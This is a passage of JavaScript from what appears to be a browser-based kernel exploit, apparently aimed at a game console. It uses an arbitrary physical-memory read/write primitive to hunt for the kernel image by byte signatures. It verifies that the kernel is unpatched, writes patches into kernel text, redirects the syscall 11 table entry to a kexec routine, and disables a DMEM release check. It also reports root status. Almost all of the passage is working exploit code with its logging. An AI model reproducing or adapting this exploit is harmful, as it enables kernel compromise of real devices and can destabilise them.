[1671168,"89da31c0e8e787f7ff0f0b9090909090554889e583fe01742585f6753e488d05"],[1687552,"488d1597e46000b98c00000031f64889c3e8facf1d0049837e2800742d488d3d"],[1703936,"6c898df0feffffc78574feffff000000008b4870898df4feffffc78578feffff"],[1720320,"b81c0000004885f60f84cc04000066c7460220005dc38b4f2481f90100004073"],[1736704,"87f6ff0f0be8b64f5c00450fb78dc4000000498b364d63c4488d3de6ffffff4c"],[1753088,"ffbb0040000031ffb90040000041b80000000041b9010000005041546a00ffb0"],[1769472,"004989d94889fee844a8000085c00f85f3000000498b4718488b004885c04989"],[1785856,"ffffa900020000898be8000000751c4585ff742fff8bec000000753e8b83e800"],[1802240,"74564189cd4989d7498d7e70488d15c8555f00b9a20200004889759831f64c89"],[1818624,"ff41f6c002488b00488945d04c8b6708752d498dbc24f8000000488d15af215f"],[1835008,"f6c1010f8527ffffff4889dfe86ff6e8ffe91affffff662e0f1f840000000000"],[1851392,"488b3539db0002488d3d8da85e0031c0e87bca11004c8d1578a85e0031db488d"],[1867776,"4c89e74c89f24489e931f6e8b0121b00488b9b880000004885db0f8427020000"],[1884160,"000066c745b4010089459ce8005004004885c00f842f03000048c74028000000"],[1900544,"488901757848890d3c788701eb6f4839c80f84c50000004889ca488b094839c1"],[1916928,"0000e8e9d20500f745a400000200750a4c89ff31f6e826d30500498b3f488d15"],[1933312,"ff740fe888d003004989c44885c07505eb554531e40fbe3be813ca030084c074"],[1949696,"89f74489e6ba18000000b9000c0000ff5308488b45d0410fb64d004c8b30448b6028498b06488b1cc84c392b741a488bb800080000488d15cc258701488d34c8"],[1966080,"5e5dc3e8488c4e000f0b909090909090554889e5e86755180065488b04250000"],[1982464,"00b9bf00000031f6e8b3521900488b7b08488b43204839c70f84990000004c8d"],[1998848,"83ff01740e6683ff0f74088b0a018bcc000000b900010000038bbc000000898b"],[2015232,"bf0040000041b900400000ba0201000049c7c0ffffffff31c94c89ee48891c24"],[2031616,"5c0031c0e8777de5ff488b7dc04885ff740c488d35e70c3301e8c296e1ff488d"],[2048000,"ff418d04c26bc03c4401c86bc03c4401c083f9650f42fa8d840780a35e8d4863"],[2064384,"c513468d0c1a31cd89d94489ca09c131ef89ddc1c21a21c521f109e9488bac24"],[2080768,"059b0e5602448a6d10448b9df4feffff31c9a9ff3f00000f85350300004180fd"]];
                var KPRE = {"d1179403647":[0],"d3509882184":[1],"d2370306368":[2],"d139962":[3],"d1962902856":[4],"d2582118400":[5],"d1779797320":[6],"d1291815244":[7],"d2303262719":[8],"d2202604291":[9],"d3118997739":[10],"d251723776":[11],"d3850979413":[12,18,26,39,57,63,73,96],"d3054453019":[13],"d1977634107":[14],"d3277651968":[15],"d3054446656":[16],"d54589056":[17],"d3358887240":[19],"d4270410983":[20],"d3719954546":[21],"d1150944649":[22],"d2893525069":[23],"d822083609":[24],"d1208716104":[25],"d138448200":[27],"d814434304":[28],"d4130406400":[29],"d2303459328":[30],"d251984003":[31],"d2512054518":[32],"d166199408":[33],"d276113496":[34],"d1208541889":[35],"d1832226120":[36],"d1092580544":[37],"d280213760":[38],"d3343499357":[40],"d1291290956":[41],"d166262321":[42],"d3204476411":[43],"d3641019720":[44],"d4294967088":[45],"d2022033152":[46],"d3120562176":[47],"d4172746691":[48],"d3362342914":[49],"d2370371583":[50],"d2336751616":[51],"d3247000063":[52],"d88902977":[53],"d1090519041":[54],"d678986568":[55],"d3296937999":[56],"d3158439760":[58],"d2088600385":[59],"d4089825620":[60],"d2696446975":[61],"d10430":[62],"d3506429833":[64],"d1040187390":[65],"d1170223429":[66],"d1170813426":[67],"d3119051401":[68],"d3892314113":[69],"d813663041":[70],"d2315536008":[71],"d447":[72],"d55052482":[74],"d1912797827":[75],"d4270410944":[76],"d1207985768":[77],"d1581342017":[78],"d22722063":[79],"d7096":[80],"d148":[81],"d2425393362":[82],"d807683209":[83],"d3099034763":[84],"d1208912713":[85],"d3380954416":[86],"d648":[87],"d729137285":[88],"d2692814912":[89],"d265309499":[90],"d153980236":[91],"d3229941780":[92],"d5":[93],"d1259450":[94],"d3898":[95],"d33852692":[97],"d3704068":[98],"d549028710":[99],"d4203302134":[100],"d3938782443":[101],"d3224492681":[102],"d2534772040":[103],"d4035807596":[104],"d7352":[105],"d268433031":[106],"d1073789951":[107],"d3649652992":[108],"d11141119":[109],"d2302760564":[110],"d3237364223":[111],"d251773430":[112],"d959810376":[113],"d1290242380":[114],"d3345350656":[115],"d1963034952":[116],"d3924295680":[117],"d3893327103":[118],"d2302998409":[119],"d3905117534":[120],"d12564736":[121],"d1946288003":[122],"d4194495":[123],"d3224436828":[124],"d76366335":[125],"d2370180037":[126],"d1443797765":[127]};
                var KX_KPB = 0, kHit = null, kProbed = 0, kT0 = Date.now();
                (function(){
				  // Batch size is derived from the live NORD descriptor budget
                  // and remaining VA capacity. The old fixed 200-page batch
                  // needs 305 descriptors, so it fails when NORD is smaller.
                  // Count exactly the same L2/L1/leaf/freeB entries as reaim().
                  var STRIDE = 0x200000, TOTAL_PROBES = 400, MAX_BATCH = 200;
                  var kRounds = 0, kNext = 0;
                  function huntDescNeed(firstPhys, count) {
                    var LS = {}, L1 = {}, L2 = {};
                    for (var h = 0; h < count; h++) {
                      var dd = dOf(firstPhys + h * STRIDE) >>> 0;
                      var kk = dd >>> 6, bb = dd & 63;
                      LS[kk + ":" + bb] = 1;
                      L1[(0x1000 + (kk >>> 6)) + ":" + (kk & 63)] = 1;
                      L2[kk >>> 6] = 1;
                    }
                    var bits = 0, v = count;
                    while (v) { bits += v & 1; v >>>= 1; }
                    return Object.keys(LS).length + Object.keys(L1).length
                         + Object.keys(L2).length + bits;
                  }
                  while (kNext < TOTAL_PROBES && !KX_KPB) {
                    var remainVA = RA.cap_blocks - RA.cursor;
                    var take = Math.min(MAX_BATCH, TOTAL_PROBES - kNext, remainVA);
                    while (take > 0 && huntDescNeed(kNext * STRIDE, take) > NORD)
                      take--;
                    if (take < 1) {
                      CK("KX0-HUNT-VA", "stopped at probe " + kNext
                         + ": remaining VA " + remainVA + " blocks, NORD " + NORD
                         + " cannot fit even one probe");
                      break;
                    }
                    var r0 = kNext * STRIDE, ds = [], ps = [];
                    for (var j = 0; j < take; j++) {
                      var ph = r0 + j * STRIDE;
											 
                      ps.push(ph); ds.push(dOf(ph));
                    }
										  
                    kRounds++;
                    var needSlots = huntDescNeed(r0, take);
                    CK("KX0-HUNT-BATCH", "start " + h32(r0) + " pages " + take
                       + " descriptors " + needSlots + "/" + NORD
                       + " VA remaining " + remainVA);
                    var RH = reaim(ds, "khunt");
                    if (!RH.OK) {
                      CK("KX0-HUNT-ERR", "reaim failed at " + h32(r0)
                         + " after " + kProbed + " probes: " + RH.ERR);
                      break;
                    }
                    for (var j2 = 0; j2 < ps.length && !KX_KPB; j2++) {
                      var bs2 = RH.va.add32(j2 * 0x10000);
                      kProbed++;
                      var dv = p.read4(bs2) >>> 0;
                      var cands = KPRE["d" + dv];
                      if (!cands) continue;
                      for (var ci = 0; ci < cands.length; ci++) {
                        var row = KSIG[cands[ci]];
                        var want = row[1], nb = want.length / 2;
                        if (rdB(bs2, 0, nb) !== want) continue;
                        if (ps[j2] < row[0]) continue;
                        KX_KPB = ps[j2] - row[0];
                        kHit = "page " + h32(ps[j2]) + " carries the "
                             + nb + "-byte signature of rva "
                             + h32(row[0]) + " => KPB " + h32(KX_KPB);
                        break;
                      }
                    }
					kNext += take;
                  }
                })();
                CK("KX0-HUNT", kProbed + " pages probed on a 2 MiB grid "
                   + "in " + (Date.now() - kT0) + " ms ; VA "
                   + RA.cursor + "/" + RA.cap_blocks + " ; "
                   + (kHit ? kHit : "NO MATCH"));
                if (!KX_KPB) throw "the kernel image was not located";
                // derived from the STOCK sysent[11].sy_call further down,
                // which is NOSYS and therefore names the base itself.
                var KX_TXT = 0;

                var kxc = {};
                function kxMap1(ph, tag){
                  var pgn = Math.floor(ph / 65536);
                  if (kxc["o" + pgn])
                    return { ok: true, va: kxc["o" + pgn],
                             off: ph - pgn * 65536 };
                  var Rm = reaim([dOf(pgn * 65536)], tag);
                  if (!Rm.OK) return { ok: false, err: Rm.ERR };
                  kxc["o" + pgn] = Rm.va;
                  return { ok: true, va: Rm.va, off: ph - pgn * 65536 };
                }
                function rdB(base, off, n){
                  var out = "";
                  for (var k = 0; k < n; k++) {
                    var a2 = off + k;
                    var d = p.read4(base.add32(a2 & ~3)) >>> 0;
                    out += ("0" + ((d >>> ((a2 & 3) * 8)) & 0xff)
                            .toString(16)).slice(-2);
                  }
                  return out;
                }
                // a DMAP pointer string -> physical, with the high
                // half CHECKED against this boot's base rather than
                // assumed.
                function kxPhys(s2, what){
                  var hi = s2.slice(0, s2.length - 8);
                  var lo = parseInt(s2.slice(-8), 16) >>> 0;
                  if (hi !== RA.DMAP_HI)
                    throw what + " " + s2 + " is not a DMAP pointer "
                        + "for this boot (" + RA.DMAP_HI + ")";
                  return lo;
                }
                function kxQ(ph, tag){
                  var m = kxMap1(ph, tag);
                  if (!m.ok) throw tag + ": " + m.err;
                  if ((m.off & 7) !== 0 || m.off > 0xfff8)
                    throw tag + ": qword at a bad page offset";
                  return { lo: p.read4(m.va.add32(m.off)) >>> 0,
                           hi: p.read4(m.va.add32(m.off + 4)) >>> 0 };
                }
                function kxFrame(hi, lo, mask){
                  return (hi & 0xfffff) * 4294967296
                       + ((lo & mask) >>> 0);
                }

                // ---- 1..3 REPLACED BY A MEASUREMENT -----------
                // The page-table walk needed our proc, the slide and
                // the DMAP base -- three boot-dependent quantities,
                // and run 2 lost all three. The kernel image is
                // physically contiguous (proved last boot: five 2 MiB
                // PDEs in strict 0x200000 steps) and its base was read
                // this boot from the image's own bytes, so:
                //
                //        physical(rva) = KPB + rva
                //
                // Nothing here is carried from another boot. If the
                // contiguity assumption ever breaks, the 29-site stock
                // compare below fails and NOTHING is written.
                RA.KX.step = "direct";
                var all = [];
                for (var si = 0; si < KX_SITES.length; si++)
                  all.push([KX_SITES[si][0], KX_SITES[si][1], "site", KX_SITES[si][2]]);
                for (var ii = 0; ii < KX_INV.length; ii++)
                  all.push([KX_INV[ii][0], KX_INV[ii][1], "inv", null]);
                var kxMaxRva = 0;
                for (var mr = 0; mr < all.length; mr++)
                  if (all[mr][0] > kxMaxRva) kxMaxRva = all[mr][0];
                CK("KX1-KPB", "kernel physical base " + h32(KX_KPB)
                   + " ; rva -> phys is a direct add ; " + all.length
                   + " target rows ; highest rva " + h32(kxMaxRva));
                function kxPhysOf(rva){
                  if (!(rva >= 0) || rva > 0x2000000) return -1;
                  return KX_KPB + (rva >>> 0);
                }

                // ---- 4. one batched map for every target page ---
                RA.KX.step = "batch";
                var pset = {}, plist = [];
                for (var a5 = 0; a5 < all.length; a5++) {
                  var ph5 = kxPhysOf(all[a5][0]);
                  if (ph5 < 0) continue;
                  var n5 = all[a5][1] === null
                           ? 8 : all[a5][1].length / 2;
                  if (Math.floor(ph5 / 65536)
                      !== Math.floor((ph5 + n5 - 1) / 65536))
                    throw "site " + h32(all[a5][0])
                        + " straddles a 64 KiB page";
                  var pb5 = Math.floor(ph5 / 65536) * 65536;
                  if (!pset["p" + pb5]) {
                    pset["p" + pb5] = 1; plist.push(pb5); }
                }
                plist.sort(function(x, y){ return x - y; });
                var dl = [];
                for (var d5 = 0; d5 < plist.length; d5++)
                  dl.push(dOf(plist[d5]));
                CK("KX5-BATCH", "one reaim for " + plist.length
                   + " pages: " + plist.map(h32).join(" "));
                var RB = reaim(dl, "kxbatch");
                if (!RB.OK) throw "batched map FAILED: " + RB.ERR;
                CK("KX6-BATCH-OK", plist.length + " pages at "
                   + RB.va_s + " with " + RB.ndesc
                   + " descriptors, kmax " + h32(RB.kmax));
                var pidx = {};
                for (var q5 = 0; q5 < plist.length; q5++)
                  pidx["p" + plist[q5]] = q5;
                function kxBase(ph6){
                  var pb6 = Math.floor(ph6 / 65536) * 65536;
                  return { bs: RB.va.add32(pidx["p" + pb6] * 0x10000),
                           o: ph6 - pb6 };
                }

                // ---- 5. the stock bytes, site by site -----------
                RA.KX.step = "compare";
                var good = 0, bad = 0, skipped = 0, badtxt = [], dump = [];
                var alreadyPatched = 0, patchTotal = 0, invBad = 0;
                for (var c5 = 0; c5 < all.length; c5++) {
                  var rva5 = all[c5][0], want5 = all[c5][1];
                  var kind5 = all[c5][2], post5 = all[c5][3];
                  if (kind5 === "site" && post5 !== null) patchTotal++;
                  if (want5 === null) { skipped++;
                    dump.push(h32(rva5) + "=computed-at-write-time");
                    continue; }
                  var pp5 = kxPhysOf(rva5);
                  if (pp5 < 0) { skipped++;
                    if (kind5 === "inv") invBad++;
                    dump.push(h32(rva5) + "=no-PDE"); continue; }
                  var B5 = kxBase(pp5);
                  var got5 = rdB(B5.bs, B5.o, want5.length / 2);
                  var m5 = (got5 === want5);
                  if (m5) good++; else {
                    bad++;
                    if (kind5 === "inv") invBad++;
                    if (kind5 === "site" && post5 !== null && got5 === post5)
                      alreadyPatched++;
                    badtxt.push(h32(rva5) + " want " + want5
                                + " got " + got5); }
                  dump.push(h32(rva5) + "@" + h32(pp5) + "=" + got5
                            + (m5 ? "" : "!!"));
                }
                RA.KX.good = good; RA.KX.bad = bad;
                RA.KX.skipped = skipped;
                RA.KX.alreadyPatched = alreadyPatched;
                RA.KX.patchTotal = patchTotal;
                RA.KX.alreadyPatchedAll = (bad > 0 && invBad === 0
                  && alreadyPatched === patchTotal && bad === alreadyPatched);
                RA.KX.ok = (bad === 0 && good > 0);
                CK("KX7-STOCK", good + " site(s) hold their STOCK "
                   + "bytes, " + bad + " differ, " + skipped
                   + " not checkable"
                   + (bad ? ("  ||  " + badtxt.join("  |  ")) : ""));
                CK("KX8-ROWS", dump.join(" "));
                CK("KX9-VERDICT", RA.KX.ok
                   ? ("ALL " + good + " checkable sites are stock. "
                      + "The kernel is UNPATCHED and every address "
                      + "was walked for THIS boot.")
                   : ("NOT clean: " + bad + " differ. Do not write."));
                if (RA.KX.alreadyPatchedAll) {
                  var app = kxPhysOf(0x1102d88);
                  if (app >= 0) {
                    var AB5 = kxBase(app);
                    var asLo = p.read4(AB5.bs.add32(AB5.o)) >>> 0;
                    var asHi = p.read4(AB5.bs.add32(AB5.o + 4)) >>> 0;
                    RA.KX.sy_call_now = hx(asHi, asLo);
                  }
                  CK("KX9-ALREADY", "all " + alreadyPatched + "/" + patchTotal
                     + " patch sites ALREADY hold patched bytes"
                     + (RA.KX.sy_call_now ? (" (sysent[11].sy_call=" + RA.KX.sy_call_now + ")") : "")
                     + " -- kernel was patched earlier on this boot; full restart (cold boot, not Rest Mode) required");
                }

                // ============ 6. THE WRITES =====================
                RA.KXW = { rows: [], ok: false };
                var SYSENT_RVAS = { "17837440": 1, "17837448": 1,
                                    "17837484": 1 };
				if (RA.KX.alreadyPatchedAll) {
                  // The text sites already contain the post-patch bytes.
                  // Do not run the stock-only write path again. Verify the
                  // live syscall table and every patch site before allowing
                  // the next stage to proceed.
                  RA.KX.step = "already-patched-verify";
                  var SY_CALL = 0x1102d88, SY_NARG = 0x1102d80;
                  var SY_THRCNT = 0x1102dac, KEXEC_RVA = 0x170a56;
                  var spp2 = kxPhysOf(SY_CALL);
                  var npp2 = kxPhysOf(SY_NARG);
                  var tpp2 = kxPhysOf(SY_THRCNT);
                  if (spp2 < 0 || npp2 < 0 || tpp2 < 0)
                    throw "already-patched verify: sysent has no PDE";
                  var SB2 = kxBase(spp2), NB2 = kxBase(npp2), TB2 = kxBase(tpp2);
                  var sLo2 = p.read4(SB2.bs.add32(SB2.o)) >>> 0;
                  var sHi2 = p.read4(SB2.bs.add32(SB2.o + 4)) >>> 0;
                  if (sHi2 !== 0xffffffff)
                    throw "already-patched verify: sy_call is not a kernel pointer";
                  KX_TXT = (sLo2 - KEXEC_RVA) >>> 0;
                  if ((KX_TXT & 0xfff) !== 0 || KX_TXT < 0x82200000)
                    throw "already-patched verify: derived kernel base is invalid";
                  var narg2 = p.read4(NB2.bs.add32(NB2.o)) >>> 0;
                  var thrcnt2 = p.read4(TB2.bs.add32(TB2.o)) >>> 0;
                  var expectedCall2 = (KX_TXT + KEXEC_RVA) >>> 0;
                  var sysentOK2 = (sLo2 === expectedCall2 && narg2 === 2
                                   && thrcnt2 === 1);
                  RA.KXW.sysent_stock = null;
                  RA.KXW.kbase_va = hx(0xffffffff, KX_TXT);
                  RA.KXW.slide = h32((KX_TXT - 0x82200000) >>> 0);
                  RA.KXW.sysent_is_nosys = false;
                  RA.KXW.sy_call = { want: hx(0xffffffff, expectedCall2),
                    got: hx(sHi2, sLo2), ok: (sHi2 === 0xffffffff && sLo2 === expectedCall2) };
                  RA.KXW.rows.push({ label: "sy_narg", want: "0x2",
                    got: h32(narg2), ok: narg2 === 2 });
                  RA.KXW.rows.push({ label: "sy_thrcnt", want: "0x1",
                    got: h32(thrcnt2), ok: thrcnt2 === 1 });

                  // Force a cache-eviction pass, then independently re-read
                  // all configured post-patch sites. This branch performs
                  // no kernel writes.
                  try {
                    var KEV2 = alloc(8 * 1024 * 1024), kv82 = KEV2.u8;
                    for (var kxE2 = 0; kxE2 < kv82.length; kxE2 += 64)
                      kv82[kxE2] = 1;
                    CK("KX-ALREADY-EVICT", "cache eviction pass completed");
                  } catch (ke2) {
                    CK("KX-ALREADY-EVICT", "cache eviction threw: " + ke2);
                  }
                  var avok2 = 0, avbad2 = 0, avtxt2 = [];
                  RA.KXW.JLE = false;
                  for (var av2 = 0; av2 < KX_SITES.length; av2++) {
                    var arva2 = KX_SITES[av2][0], apost2 = KX_SITES[av2][2];
                    if (apost2 === null) continue;
                    var aph2 = kxPhysOf(arva2);
                    if (aph2 < 0) { avbad2++; avtxt2.push(h32(arva2) + " no PDE"); continue; }
                    var AB2 = kxBase(aph2);
                    var ag2 = rdB(AB2.bs, AB2.o, apost2.length / 2);
                    if (ag2 === apost2) avok2++;
                    else { avbad2++; avtxt2.push(h32(arva2) + " got " + ag2); }
                    if (arva2 === 4357616) RA.KXW.JLE = (ag2 === apost2);
                  }
                  RA.KXW.after_evict = { ok: avok2, bad: avbad2,
                    sy_call: RA.KXW.sy_call.ok, detail: avtxt2 };
                  RA.KXW.ok = (avbad2 === 0 && sysentOK2
                               && RA.KXW.sy_call.ok && narg2 === 2
                               && thrcnt2 === 1);
                  CK("KX-ALREADY-VERIFY", "existing patch sites " + avok2
                     + " verified, " + avbad2 + " failed; sysent "
                     + RA.KXW.sy_call.got + ", narg=" + narg2
                     + ", thrcnt=" + thrcnt2 + "; no writes performed");
                  if (RA.KXW.ok && RA.KXW.JLE === true) {
                    sr.VERDICT = "SAFE-TO-DIE"; sr.SAFE = true;
                    sr.method = "verified-existing-jle-patch";
                    try { window.__SR_SAFE = true; window.__SR = sr; }
                    catch (eAlready) { }
                    CK("SR-TEXT", "existing safe-release patch independently verified");
                  } else {
                    RA.KXW.ok = false;
                    CK("KX-ALREADY-REFUSED", "existing kernel state did not pass every verification; safe release remains disabled");
                  }
                } else if (!RA.KX.ok) {
                  CK("KXW-REFUSED", "the stock check did not pass "
                     + "-- NOTHING was written");
                } else {
                  function wrSite(rva, post, label){
                    // the (L3,L2) pair is the key now, not L2 alone:
                    // this boot the sites live under L3[511] and the
                    // old "f"+i2 lookup would miss EVERY one of them.
                    var ph = kxPhysOf(rva);
                    if (ph < 0) return { rva: h32(rva), ERR: "no PDE" };
                    var BB2 = kxBase(ph);
                    var bs = BB2.bs, o = BB2.o, n = post.length / 2;
                    var cur = rdB(bs, o, n);
                    var R2 = { rva: h32(rva), phys: h32(ph), label: label,
                               was: cur, want: post };
                    if (cur === post) { R2.ok = true; R2.store = "already";
                                        R2.got = cur; return R2; }
                    var fst = -1, lst = -1;
                    for (var ci2 = 0; ci2 < n; ci2++)
                      if (cur.substr(ci2 * 2, 2) !== post.substr(ci2 * 2, 2)) {
                        if (fst < 0) fst = ci2;
                        lst = ci2;
                      }
                    var L = lst - fst + 1;
                    var sa = o + fst;
                    R2.run = "+" + fst + " len " + L;
                    if (L === 3 || L > 4) {
                      R2.ERR = "changed run of " + L + " bytes has no single "
                             + "store -- REFUSED"; R2.ok = false; return R2; }
                    if ((sa >> 6) !== ((sa + L - 1) >> 6)) {
                      R2.ERR = "the run crosses a 64-byte line -- REFUSED";
                      R2.ok = false; return R2; }
                    var val = 0;
                    for (var bi2 = L - 1; bi2 >= 0; bi2--)
                      val = ((val * 256)
                             + parseInt(post.substr((fst + bi2) * 2, 2), 16));
                    val = val >>> 0;
                    var ad = bs.add32(sa);
                    if (L === 1) { p.write1(ad, val); R2.store = "write1"; }
                    else if (L === 2) { p.write2(ad, val); R2.store = "write2"; }
                    else { p.write4(ad, val); R2.store = "write4"; }
                    R2.stored = h32(val);
                    R2.got = rdB(bs, o, n);
                    R2.ok = (R2.got === post);
                    return R2;
                  }
                  function wrDword(rva, val, label){
                    var ph = kxPhysOf(rva);
                    if (ph < 0) return { rva: h32(rva), ERR: "no PDE" };
                    var BB3 = kxBase(ph);
                    var bs = BB3.bs, o = BB3.o;
                    var cur = p.read4(bs.add32(o)) >>> 0;
                    if (cur !== (val >>> 0)) p.write4(bs.add32(o), val >>> 0);
                    var got = p.read4(bs.add32(o)) >>> 0;
                    return { rva: h32(rva), phys: h32(ph), label: label,
                             want: h32(val), was: h32(cur), got: h32(got),
                             ok: (got === (val >>> 0)) };
                  }

                  // -- 6a. sysent[11].sy_call is READ first: it is the
                  //    one row the ELF cannot supply, and NOSYS
                  //    predicts it, so it is a free check on the
                  //    slide AND on the whole walk.
                  var SY_CALL = 0x1102d88, NOSYS_RVA = 0x1c0710;
                  var KEXEC_RVA = 0x170a56;
                  var spp = kxPhysOf(SY_CALL);
                  if (spp < 0) throw "sysent has no PDE";
                  var SB = kxBase(spp);
                  var sbase = SB.bs, soff = SB.o;
                  var s_lo = p.read4(sbase.add32(soff)) >>> 0;
                  var s_hi = p.read4(sbase.add32(soff + 4)) >>> 0;
                  // The slide is no longer an input -- it is an
                  // OUTPUT. sysent[11] is NOSYS on a stock kernel, so
                  // this one qword names the kernel's runtime base.
                  if (s_hi !== 0xffffffff)
                    throw "sysent[11].sy_call " + hx(s_hi, s_lo)
                        + " is not a kernel pointer";
                  KX_TXT = (s_lo - NOSYS_RVA) >>> 0;
                  if ((KX_TXT & 0xfff) !== 0)
                    throw "derived kernel VA base "
                        + hx(0xffffffff, KX_TXT) + " is not page aligned";
                  if ((KX_TXT >>> 0) < 0x82200000)
                    throw "derived kernel VA base "
                        + hx(0xffffffff, KX_TXT) + " is below the link base";
                  RA.KXW.sysent_stock = hx(s_hi, s_lo);
                  RA.KXW.kbase_va = hx(0xffffffff, KX_TXT);
                  RA.KXW.slide = h32((KX_TXT - 0x82200000) >>> 0);
                  RA.KXW.sysent_is_nosys = true;
                  CK("KXW0-SYSENT", "sysent[11].sy_call stock "
                     + hx(s_hi, s_lo) + " is NOSYS => kernel VA base "
                     + hx(0xffffffff, KX_TXT) + " (slide "
                     + RA.KXW.slide + ")");

                  var wok = 0, wbad = 0;
                  for (var kxWi = 0; kxWi < KX_SITES.length; kxWi++) {
                    var kxWr = KX_SITES[kxWi][0];
                    var wp = KX_SITES[kxWi][2];
                    if (wp === null) continue;
                    if (SYSENT_RVAS["" + kxWr]) continue;
                    var W1 = wrSite(kxWr, wp, "text");
                    RA.KXW.rows.push(W1);
                    if (W1.ok) wok++; else wbad++;
                  }
                  CK("KXW1-TEXT", wok + " text patch(es) read back "
                     + "exactly, " + wbad + " did not");

                  var kexLo = (KX_TXT + KEXEC_RVA) >>> 0;
                  p.write8(sbase.add32(soff),
                           new int64(kexLo, 0xffffffff));
                  var g_lo = p.read4(sbase.add32(soff)) >>> 0;
                  var g_hi = p.read4(sbase.add32(soff + 4)) >>> 0;
                  RA.KXW.sy_call = { want: hx(0xffffffff, kexLo),
                    got: hx(g_hi, g_lo),
                    ok: (g_hi === 0xffffffff && g_lo === kexLo) };
                  var Wn = wrDword(0x1102d80, 2, "sy_narg");
                  var Wt = wrDword(0x1102dac, 1, "sy_thrcnt");
                  RA.KXW.rows.push(Wn); RA.KXW.rows.push(Wt);
                  CK("KXW2-SYSENT", "sy_call " + RA.KXW.sy_call.got
                     + " ok=" + RA.KXW.sy_call.ok + " | sy_narg "
                     + Wn.was + "->" + Wn.got + " ok=" + Wn.ok
                     + " | sy_thrcnt " + Wt.was + "->" + Wt.got
                     + " ok=" + Wt.ok);

                  // -- 6b. evict, then read EVERY site again.
                  //    DX-CACHE measured a write that was in DRAM
                  //    while a stale clean line kept answering, so a
                  //    read-back before the eviction proves nothing.
                  try {
                    var KEV = alloc(8 * 1024 * 1024);
                    var kv8 = KEV.u8, kvs = 0;
                    for (var kxKi = 0; kxKi < kv8.length; kxKi += 64)
                      kvs += kv8[kxKi];
                    for (var kj = 0; kj < kv8.length; kj += 64)
                      kv8[kj] = 1;
                    CK("KXW3-EVICT", "streamed " + (kv8.length >> 20)
                       + " MiB of our own WB memory after the writes "
                       + "(sum " + kvs + ")");
                  } catch (kvE) {
                    CK("KXW3-EVICT", "eviction threw: " + kvE); }

                  var vok = 0, vbad = 0, vtxt = [];
                  for (var kxVi = 0; kxVi < KX_SITES.length; kxVi++) {
                    var kxVr = KX_SITES[kxVi][0];
                    var vp = KX_SITES[kxVi][2];
                    if (vp === null) continue;
                    var vpp = kxPhysOf(kxVr);
                    if (vpp < 0) continue;
                    var VB = kxBase(vpp);
                    var vg = rdB(VB.bs, VB.o, vp.length / 2);
                    if (kxVr === 4357616) RA.KXW.JLE = (vg === vp);
                    if (vg === vp) vok++;
                    else { vbad++; vtxt.push(h32(kxVr) + " want " + vp
                                             + " got " + vg); }
                  }
                  var vs_lo = p.read4(sbase.add32(soff)) >>> 0;
                  var vs_hi = p.read4(sbase.add32(soff + 4)) >>> 0;
                  var syOK = (vs_hi === 0xffffffff && vs_lo === kexLo);
                  RA.KXW.after_evict = { ok: vok, bad: vbad,
                    sy_call: syOK, detail: vtxt };
                  RA.KXW.ok = (vbad === 0 && syOK
                               && RA.KXW.sy_call.ok && Wn.ok && Wt.ok);
                  CK("KXW4-REREAD", "after the eviction: " + vok
                     + " patched value(s) still correct, " + vbad
                     + " not; sy_call " + hx(vs_hi, vs_lo)
                     + " ok=" + syOK
                     + (vbad ? ("  ||  " + vtxt.join("  |  ")) : ""));
                  out.KXSELF = { kpb: KX_KPB, txt: KX_TXT >>> 0 };
                  CK("KXW5-VERDICT", RA.KXW.ok
                     ? ("KERNEL PATCHED: 25 text sites + sysent[11] "
                        + "(sy_call = kbase+0x170a56 = "
                        + hx(0xffffffff, kexLo)
                        + ", narg 2, thrcnt 1). syscall 11 is armed "
                        + "and was NOT called from here.")
                     : "INCOMPLETE -- see KXW4; do not call syscall 11.");
                  // ================================================
                  // THE EXIT PANIC IS FIXED HERE, IN ONE BRANCH.
                  //
                  //   82627de6  mov  eax,[r13+4Ch]      ; freeB
                  //   82627dea  add  eax,[r13+48h]      ; + freeA
                  //   82627dee  test eax,eax
                  //   82627df0  jle  82627F23           ; <- THIS
                  //
                  // Taking it unconditionally skips the DMEM release
                  // walk -- 82478320 returning 2 is what panics
                  // "failed to free DMEM: %d" at 823107F0. Nothing
                  // else is skipped: 82627F23 onward is the complete
                  // normal teardown -- mtx_lock (vm_blockpool.c:546),
                  // LIST_REMOVE with both sanity checks,
                  // dec dword_FFFFFFFF844CD270[idx], mtx_unlock, and
                  // free(pool, 83C77CC0). It is exactly the path pool
                  // W already took when it closed cleanly at 0,0.
                  // ================================================
                  if (RA.KXW.JLE === true) {
                    sr.VERDICT = "SAFE-TO-DIE"; sr.SAFE = true;
                    sr.method = "jle -> jmp at .text rva 0x427df0";
                    try { window.__SR_SAFE = true; window.__SR = sr; }
                    catch (e9) { }
                    CK("SR-TEXT", "82627df0 now reads 90e92d010000 and it "
                       + "verified after the eviction. The blockpool "
                       + "destructor's DMEM release walk is unreachable "
                       + "for EVERY pool in the system, so no process "
                       + "exit can panic. The jump target is unchanged "
                       + "(82627F23), so the unlink, the "
                       + "dword_FFFFFFFF844CD270[idx] decrement, the "
                       + "mtx_unlock and the free(pool) all still run. "
                       + "Cost: DMEM blocks leak until reboot.");
                  } else {
                    CK("SR-TEXT", "the jle->jmp patch did NOT verify (JLE="
                       + RA.KXW.JLE + ") -- falling back to pinning "
                       + "f_count on each pool that is still open.");
                  }
                }
              } catch (kxE) {
                RA.KX.EXC = "" + kxE;
                CK("KX-EXC", "stopped at step '" + RA.KX.step
                   + "': " + kxE);
              }
              })();
              } else {
                CK("KX-SKIP", "not enough VA budget left for the kernel hunt -- the kexec stage did not run");
              }
              // ⭐ SAFE RELEASE RUNS HERE, not at the end. Fire BD put it
              // after the teardown and reaim was already dead there --
              // "freeB 0x0 != wanted 0x1" -- because the 44 neighbourhood
              // pools had just been closed. At THIS point the engine is
              // demonstrably alive: the kexec stage mapped 10 kernel pages
              // with it two steps ago.
              for (var srk = 0; srk < keep.length; srk++) srNote(keep[srk]);
              srRun(srLeft, "post-kexec");
              RA.summary = { dmap_hi: RA.DMAP_HI, mypid: RA.MYPID,
                             procs: RA.procs.length,
                             bfs_rounds: RA.bfs.length,
                             va_blocks_used: RA.cursor,
                             va_blocks_cap: RA.cap_blocks,
                             slide: RA.slide, ours: RA.OURS,
                             ROOT: !!(RA.ROOT && RA.ROOT.ROOT) };
              CK("R-SUMMARY", "procs " + RA.procs.length + " | bfs "
                 + RA.bfs.length + " | VA " + RA.cursor + "/" + RA.cap_blocks
                 + " blocks | slide "
                 + (RA.slide ? RA.slide.slide : "unknown") + " | ROOT "
                 + !!(RA.ROOT && RA.ROOT.ROOT));
            }
            if (false) {
              // read twice: the alias is not coherent on the first read, the
              // same lesson the gate and the 82628850 clear both taught.
